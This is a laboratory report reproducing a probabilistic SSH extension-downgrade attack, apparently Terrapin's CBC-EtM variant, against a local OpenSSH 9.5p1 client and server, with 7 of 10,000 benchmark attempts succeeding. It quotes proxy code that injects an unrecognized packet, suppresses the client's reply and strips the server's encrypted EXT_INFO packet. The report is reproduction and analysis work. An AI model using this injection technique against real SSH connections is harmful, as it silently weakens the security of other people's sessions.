# Experiment 3 — CBC-EtM Extension Downgrade Using UNKNOWN

## 1. Objective

This experiment evaluates the probabilistic SSH extension-downgrade attack against CBC encryption with Encrypt-then-MAC (CBC-EtM), using unrecognized handshake messages to manipulate sequence counters and generate an encrypted SSH_MSG_UNIMPLEMENTED response. The experiment uses the authors' benchmark implementation to perform 10,000 connection attempts against an OpenSSH client.

The completed benchmark reported **7 successful attempts out of 10,000**, corresponding to an observed success rate of **0.07%**. Success is defined by the benchmark as progression to the client's authentication-rejection stage, identified by a final log line containing `Permission denied`.

## 2. Experimental configuration

| Parameter | Configuration |
|---|---|
| Server | OpenSSH 9.5p1 |
| Client | OpenSSH 9.5p1 |
| Encryption algorithm | aes128-cbc |
| MAC algorithm | hmac-sha2-256-etm@openssh.com |
| Server endpoint | 127.0.0.1:2200 |
| Proxy endpoint used by client | 127.0.0.1:2201 |
| Attack variant | CBC-EtM (Unknown) |
| Number of attempts | 10,000 |
| Container networking | Docker host networking |
| Login username | victim |

The client connects to the proxy, which establishes a separate connection to the server and modifies the handshake traffic. The server and client are configured to use the same CBC-EtM algorithm combination.

### Execution command

The benchmark was executed from the original artifact project:

```bash
bash scripts/bench-ext-downgrade.sh
```

The interactive selections were:

- Attack variant: `1` — CBC-EtM (Unknown).
- Client implementation: `1` — OpenSSH 9.5p1.

### Preserved artifacts

| Artifact | Contents |
|---|---|
| [Benchmark launcher](scripts/bench-ext-downgrade.sh) | Environment configuration, trial loop, and success classification |
| [Attack implementation](scripts/ext_downgrade_cbc_unknown.py) | UNKNOWN injection, handshake forwarding, and encrypted-prefix removal |
| [Benchmark screenshot](evidence/benchmark_result.png) | Original terminal evidence of selections, completion, and aggregate count |
| [Benchmark summary](logs/benchmark_summary.txt) | Labelled transcription of the aggregate result and configuration |

## 3. Benchmark procedure

### Server and proxy configuration

The launcher fixes the trial count and initializes the success counter:

```bash
TRIALS=10000
SUCCESS=0
```

The server receives the following algorithm restrictions:

```bash
-o Ciphers=aes128-cbc -o MACs=hmac-sha2-256-etm@openssh.com
```

Selecting the UNKNOWN variant chooses:

```bash
POC_VARIANT_NAME="CBC-EtM (Unknown)"
POC_IMAGE="terrapin-artifacts/ext-downgrade-cbc-unknown"
```

The proxy listens on port 2201 and forwards connections to the server on port 2200. For each trial, the launcher creates a client container, runs an SSH connection through the proxy, inspects the client's final log line, and removes that client container.

### Success classification

For the OpenSSH client, the relevant code is:

```bash
docker logs -n 1 "$CLIENT_CONTAINER_NAME" 2>&1 | grep "Permission denied" > /dev/null 2>&1
if [[ $? -eq 0 ]]; then
  SUCCESS=$((SUCCESS + 1))
fi
docker rm "$CLIENT_CONTAINER_NAME" > /dev/null 2>&1
```

The classifier counts a trial when the final client log line contains `Permission denied`. Within this benchmark, that message serves as an operational indicator that the connection survived the manipulated key transition and continued into authentication.

Successful account login is not the benchmark criterion. Authentication rejection after continued encrypted communication is distinct from an earlier transport failure caused by malformed packets or counter mismatch.

## 4. Attack implementation

### Construction of the unrecognized message

The proxy defines the following serialized packet:

```python
rogue_unknown_msg = unhexlify('0000000C060900000000000000000000')
```

| Field | Encoded value | Interpretation |
|---|---|---|
| Packet length | 0000000C | 12 bytes following the length field |
| Padding length | 06 | Six padding bytes |
| Message number | 09 | Unrecognized message number in the tested handshake context |
| Remaining bytes | Zero-valued bytes | Completes the packet body and padding |

The complete serialized packet is 16 bytes. UNKNOWN is the attack variant's descriptive name, rather than the name of a standard SSH message type. The unrecognized message elicits SSH_MSG_UNIMPLEMENTED from the receiving endpoint.

### First injection toward the client

After forwarding version strings and KEXINIT messages, the proxy receives the client's key-exchange initiation. Before forwarding that initiation to the server, it injects the unrecognized packet toward the client:

```python
client_kex_init = client_socket.recv(35000)
client_socket.send(rogue_unknown_msg)
_ = client_socket.recv(35000)
server_socket.send(client_kex_init)
```

The client processes an additional incoming packet and generates an SSH_MSG_UNIMPLEMENTED response. The proxy reads and suppresses that response rather than forwarding it to the server. Consequently, the client-side receive and send packet counts are affected without the corresponding extra messages being processed by the server.

### Second injection toward the server

The proxy then reads the server's response and sends the same unrecognized packet toward the server:

```python
server_response = server_socket.recv(35000)
server_socket.send(rogue_unknown_msg)
```

This additional client-to-server packet compensates for the extra client packet that the proxy suppressed. It also causes the server to generate an SSH_MSG_UNIMPLEMENTED response, which becomes part of the subsequent server-to-client encrypted traffic.

The two injections therefore have related but different roles: the first manipulates the client's state and produces a suppressed client response; the second adjusts the server's corresponding receive state and elicits the encrypted server response used in the probabilistic continuation.

### Removal of EXT_INFO

The proxy locates the boundary after the server's unencrypted key-exchange reply and NEWKEYS using their length fields:

```python
server_kex_reply_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[:LENGTH_FIELD_LENGTH], byteorder='big')
server_newkeys_start = server_kex_reply_length
server_newkeys_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[server_newkeys_start:
                    server_newkeys_start + LENGTH_FIELD_LENGTH],
    byteorder='big')
server_extinfo_start = server_newkeys_start + server_newkeys_length
client_socket.send(server_response[:server_extinfo_start])
```

`LENGTH_FIELD_LENGTH` is four. The proxy forwards only the prefix ending after NEWKEYS and omits the remaining buffered suffix intended to contain encrypted EXT_INFO. It does not decrypt EXT_INFO or construct a replacement MAC.

After `perform_attack` returns, forwarding threads relay subsequent traffic in both directions.

This laboratory implementation assumes that the relevant server messages arrive together in the read buffer. It does not implement general SSH framing over an arbitrarily segmented TCP stream. That assumption is part of the reproduction environment.

## 5. Why continuation is probabilistic

CBC links each ciphertext block to the preceding ciphertext block during decryption. Removing the initial encrypted packet leaves the client without the final ciphertext block that should provide the chaining value for the following packet.

As a result, the first decrypted block of the next retained encrypted packet is corrupted. This does not imply that every block in the packet is randomized: later CBC blocks can decrypt correctly because their preceding ciphertext blocks are still present.

With Encrypt-then-MAC, preserving the retained packet's ciphertext and restoring the expected sequence-number alignment can allow its integrity check to succeed even though the client's CBC chaining state produces a corrupted first plaintext block. Authentication of the ciphertext does not by itself correct the mismatched chaining state.

The server's generated UNIMPLEMENTED response provides the packet whose initial plaintext is affected by this discontinuity. Whether the client can accept the resulting packet depends on the corrupted fields satisfying the implementation's parsing and message-handling requirements. Most attempts fail; a small fraction permit further communication.

This explains the contrast with the preceding ChaCha20-Poly1305 experiment: restoring sequence-number alignment is sufficient for continued packet processing there, whereas CBC additionally introduces a probabilistic plaintext-validity condition.

## 6. Recorded benchmark result

The terminal screenshot records the selected variant and client:

```text
[+] Selected PoC variant: 'CBC-EtM (Unknown)'
[+] Benchmarking PoC success rate against OpenSSH 9.5p1 client using PoC proxy at 127.0.0.1:2201
```

The final progress and result lines are:

```text
[+] Progress: 10000 / 10000 connection attempts done
[+] Benchmarking done: 7 out of 10000 connection attempts successful
```

The launcher subsequently reports container cleanup:

```text
[+] Stopping any remaining artifact containers
[+] Removing any remaining artifact containers
```

![Completed CBC-EtM UNKNOWN benchmark](evidence/benchmark_result.png)

### Observed rate

The empirical success rate is:

```text
7 / 10000 = 0.0007 = 0.07%
```

| Measure | Observed value |
|---|---:|
| Completed attempts | 10,000 |
| Benchmark-reported successes | 7 |
| Attempts not classified as successful | 9,993 |
| Observed success percentage | 0.07% |

The remaining 9,993 attempts did not satisfy the benchmark's final-line classifier. Without individual trial logs, they cannot be subdivided into specific transport, parsing, or execution failure categories.

## 7. Interpretation and evidence limits

The completed run demonstrates rare benchmark-classified continuation under the CBC-EtM UNKNOWN attack: seven attempts progressed far enough to meet the authors' OpenSSH authentication-stage indicator. This is consistent with the experiment's intended probabilistic behavior.

The observed 0.07% is an empirical result for this particular 10,000-attempt batch. It should not be treated as a universal attack probability or an exact reproduction of a separately reported numerical rate. A direct numerical comparison requires matching the client, cipher, attack variant, success definition, and statistical uncertainty.

The launcher deletes each client container after inspecting its final log line and removes the remaining containers during cleanup. Accordingly, the preserved evidence consists of the screenshot, the transcribed aggregate summary, and the inspected implementation. Individual successful-session transcripts and per-trial outcomes were not retained.

The benchmark therefore supports an aggregate claim under its stated classifier. It does not independently expose internal sequence counters, record EXT_INFO removal for each successful trial, establish successful account login, or measure downstream effects on signature selection or keystroke-timing protection.

## 8. Conclusion

Using the authors' CBC-EtM UNKNOWN benchmark with an OpenSSH 9.5p1 client and server, AES-128-CBC, and HMAC-SHA-256 Encrypt-then-MAC, the experiment completed 10,000 connection attempts and reported seven successes, yielding an observed rate of 0.07%.

The implementation combines two unrecognized-message injections, suppression of the client's UNIMPLEMENTED response, and removal of the server's initial encrypted EXT_INFO packet. Sequence-counter compensation allows later integrity checks to align, while the CBC chaining discontinuity makes continued processing probabilistic. The recorded aggregate result illustrates this low-probability behavior under the benchmark's authentication-stage success criterion.
